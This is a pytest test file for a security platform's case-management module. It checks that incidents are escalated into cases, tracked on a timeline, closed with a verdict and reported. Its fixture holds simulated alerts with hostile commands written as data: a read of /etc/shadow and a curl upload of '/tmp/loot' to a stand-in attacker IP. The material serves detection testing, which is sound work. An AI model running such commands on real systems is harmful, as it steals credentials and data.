"""Case management (defensive/cases.py): escalate incidents, investigate, decide, report."""

from datetime import datetime, timedelta, timezone

import pytest

from defensive import cases
from defensive.buffer import AlertBuffer
from defensive.correlation import build_incidents

T0 = datetime.now(timezone.utc) - timedelta(hours=2)


@pytest.fixture
def db(tmp_path, monkeypatch):
    from defensive import entities
    monkeypatch.setattr(entities, "_user_cache", {"0": "root", "1000": "analyst"})
    path = str(tmp_path / "platform.db")
    buf = AlertBuffer(db_path=path)

    def alert(aid, seconds, tech, argv, uid="1000", severity="medium"):
        buf.save_raw_alert({
            "type": "RAW_ALERT", "alert_id": aid, "received_at": (T0 + timedelta(seconds=seconds)).isoformat(),
            "severity": severity, "source": "Wazuh", "rule_name": f"rule {tech}", "mitre_techniques": [tech],
            "payload": {"agent": {"name": "lab-host"},
                        "data": {"audit": {"uid": uid, "auid": "4294967295", "command": argv[0],
                                           "execve": {f"a{i}": a for i, a in enumerate(argv)}}}}})
    # incident 1: discovery -> credential access ; incident 2 (an hour later): exfil to an IP
    alert("a1", 0, "T1082", ["uname", "-a"])
    alert("a2", 20, "T1003.008", ["cat", "/etc/shadow"], severity="high")
    alert("a3", 3600, "T1048.003", ["curl", "-T", "/tmp/loot", "http://203.0.113.9/up"], severity="critical")
    return path, buf


def incident_ids(path):
    return [i["id"] for i in sorted(build_incidents(db_path=path, hours=24), key=lambda i: i["start"])]


def test_escalating_an_incident_builds_the_case(db):
    path, _ = db
    first, _ = incident_ids(path)
    case_id, created = cases.create_from_incidents([first], db_path=path, hours=24)
    assert created and case_id == "CASE-0001"
    c = cases.get(case_id, db_path=path)
    assert [a["alert_id"] for a in c["alerts"]] == ["a1", "a2"]
    assert c["severity"] == "high" and c["status"] == "open"
    assert c["tactics"] == ["Credential Access", "Discovery"] or c["tactics"] == ["Discovery", "Credential Access"]
    obs = {(o["type"], o["value"]) for o in c["observables"]}
    assert {("file", "/etc/shadow"), ("process", "uname"), ("user", "analyst"), ("host", "lab-host")} <= obs
    titles = [t["title"] for t in c["tasks"]]
    assert any(t.startswith("Credential Access:") for t in titles) and any(t.startswith("Discovery:") for t in titles)
    assert any(t.startswith("T1003.008") for t in titles)
    assert titles[-2:] == cases.CLOSING_TASKS
    assert c["events"][0]["kind"] == "created" and "2 alerts" in c["events"][0]["text"]


def test_escalating_the_same_incident_twice_returns_the_same_case(db):
    path, _ = db
    first, _ = incident_ids(path)
    assert cases.create_from_incidents([first], db_path=path, hours=24) == ("CASE-0001", True)
    assert cases.create_from_incidents([first], db_path=path, hours=24) == ("CASE-0001", False)


def test_several_incidents_merge_into_one_case(db):
    path, _ = db
    ids = incident_ids(path)
    case_id, _ = cases.create_from_incidents(ids, db_path=path, hours=24)
    c = cases.get(case_id, db_path=path)
    assert len(c["alerts"]) == 3 and c["severity"] == "critical"
    assert ("ip", "203.0.113.9") in {(o["type"], o["value"]) for o in c["observables"]}


def test_unknown_incident_is_an_error(db):
    path, _ = db
    with pytest.raises(KeyError):
        cases.create_from_incidents(["INC-nope"], db_path=path, hours=24)


def test_investigation_actions_are_on_the_timeline(db):
    path, _ = db
    case_id, _ = cases.create_from_incidents(incident_ids(path)[:1], db_path=path, hours=24)
    cases.update(case_id, db_path=path, status="in_progress")
    cases.add_note(case_id, "uname then /etc/shadow within 20s: looks scripted", db_path=path)
    cases.set_task(case_id, 1, True, db_path=path)
    cases.set_observable(case_id, "file", "/etc/shadow", True, "hash file read", db_path=path)
    c = cases.get(case_id, db_path=path)
    kinds = [e["kind"] for e in c["events"]]
    assert kinds == ["created", "status", "note", "task", "ioc"]
    assert c["progress"]["done"] == 1
    ioc = c["observables"][0]
    assert (ioc["type"], ioc["value"], ioc["ioc"], ioc["note"]) == ("file", "/etc/shadow", 1, "hash file read")


def test_a_case_needs_a_verdict_to_close(db):
    path, _ = db
    case_id, _ = cases.create_from_incidents(incident_ids(path)[:1], db_path=path, hours=24)
    with pytest.raises(ValueError):
        cases.update(case_id, db_path=path, status="closed")
    cases.update(case_id, db_path=path, verdict="true_positive", summary="Credential theft simulation.", status="closed")
    c = cases.get(case_id, db_path=path)
    assert c["status"] == "closed" and c["closed_at"] and c["verdict"] == "true_positive"
    with pytest.raises(ValueError):
        cases.update(case_id, db_path=path, verdict="maybe")


def test_open_alert_ids_follow_triage(db):
    path, buf = db
    case_id, _ = cases.create_from_incidents(incident_ids(path)[:1], db_path=path, hours=24)
    assert cases.get(case_id, db_path=path)["open_alert_ids"] == ["a1", "a2"]
    buf.update_triage("a1", "true_positive", "")
    assert cases.get(case_id, db_path=path)["open_alert_ids"] == ["a2"]


def test_list_and_report(db):
    path, _ = db
    case_id, _ = cases.create_from_incidents(incident_ids(path), db_path=path, hours=24)
    cases.set_observable(case_id, "ip", "203.0.113.9", True, "exfil destination", db_path=path)
    (row,) = cases.list_cases(db_path=path)
    assert (row["case_id"], row["alert_count"], row["iocs"]) == (case_id, 3, 1)
    assert cases.list_cases(status="closed", db_path=path) == []
    md = cases.report(case_id, db_path=path)
    for section in ("## Summary", "## Scope", "## Indicators of compromise", "## ATT&CK techniques",
                    "## Investigation checklist", "## Timeline"):
        assert section in md
    assert "`203.0.113.9`: exfil destination" in md
    assert "T1048.003" in md and "ALERT [critical]" in md
